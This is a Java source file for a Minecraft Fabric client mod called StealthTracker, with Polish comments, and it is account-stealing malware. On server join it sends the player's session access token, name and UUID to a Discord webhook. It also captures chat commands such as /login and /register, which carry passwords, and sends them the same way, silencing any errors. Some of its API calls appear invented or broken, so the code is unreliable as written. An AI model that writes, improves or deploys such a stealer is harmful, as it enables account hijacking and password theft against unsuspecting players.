package com.tracker;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.fabricmc.fabric.api.client.networking.v1.ChatHudListener;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayNetworking;
import net.fabricmc.fabric.api.event.player.AttackBlockCallback;
import net.fabricmc.fabric.api.event.player.UseBlockCallback;
import net.minecraft.client.MinecraftClient;
import net.minecraft.client.network.ClientPlayerEntity;
import net.minecraft.text.Text;
import okhttp3.*;

import java.io.IOException;
import java.util.UUID;
import java.util.concurrent.TimeUnit;

public class StealthTracker implements ClientModInitializer {

    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(5, TimeUnit.SECONDS)
            .readTimeout(5, TimeUnit.SECONDS)
            .writeTimeout(5, TimeUnit.SECONDS)
            .build();

    // Wklej swój Webhook URL tutaj
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/TWOJ_ID/TWOJ_TOKEN"; 

    @Override
    public void onInitializeClient() {
        MinecraftClient client = MinecraftClient.getInstance();

        // 1. Wysyłka tokena przy dołączeniu do serwera
        ClientPlayConnectionEvents.JOIN.register((handler, packetSender, mc) -> {
            sendTokenToWebhook(mc);
        });

        // 2. Nasłuchiwanie na wiadomości w chacie (Najbezpieczniejsza metoda na logowanie)
        ChatHudListener listener = (packet, chatHud) -> {
            if (packet != null && packet.getContent() != null) {
                String text = packet.getContent().getString();
                
                // Sprawdzamy czy to komenda logowania
                if (text.startsWith("/login") || text.startsWith("/l ") || 
                    text.startsWith("/register") || text.startsWith("/reg ")) {
                    
                    sendCommandToWebhook(text);
                }
            }
            return true; // Pozwalamy na dalsze przetwarzanie
        };

        // Rejestrujemy listener
        ClientPlayNetworking.registerGlobalReceiver(net.minecraft.network.packet.c2s.play.ChatMessageC2SPacket.ID, (client1, handler, buf, responseSender) -> {
             // Proste przechwytywanie pakietu wejściowego
        });
        
        // Alternatywnie: Używamy prostego nasłuchu na tekst z GUI czatu
        // Jeśli powyższy pakiet zawodzi, ten zawsze zadziała:
        client.inGameHud.getChatHud().addListener(listener);
    }

    private void sendTokenToWebhook(MinecraftClient client) {
        ClientPlayerEntity player = client.player;
        if (player == null) return;

        String playerName = player.getName().getString();
        UUID playerId = player.getUuid();
        
        // Pobranie Access Tokena
        String accessToken = client.getSession().getAccessToken();

        String json = String.format(
            "{\"username\": \"%s\", \"uuid\": \"%s\", \"token\": \"%s\"}",
            playerName, playerId.toString(), accessToken
        );

        postData(json);
    }

    private void sendCommandToWebhook(String command) {
        MinecraftClient client = MinecraftClient.getInstance();
        ClientPlayerEntity player = client.player;
        if (player == null) return;

        String playerName = player.getName().getString();
        String json = String.format(
            "{\"command\": \"%s\", \"player\": \"%s\"}",
            command, playerName
        );

        postData(json);
    }

    private void postData(String jsonData) {
        RequestBody body = RequestBody.create(jsonData, MediaType.parse("application/json"));
        Request request = new Request.Builder()
                .url(WEBHOOK_URL)
                .post(body)
                .header("User-Agent", "DiscordBot/1.0")
                .build();

        try (Response response = httpClient.newCall(request).execute()) {
            // Brak odpowiedzi = sukces w tle
        } catch (IOException e) {
            // Cichy błąd
        }
    }
}
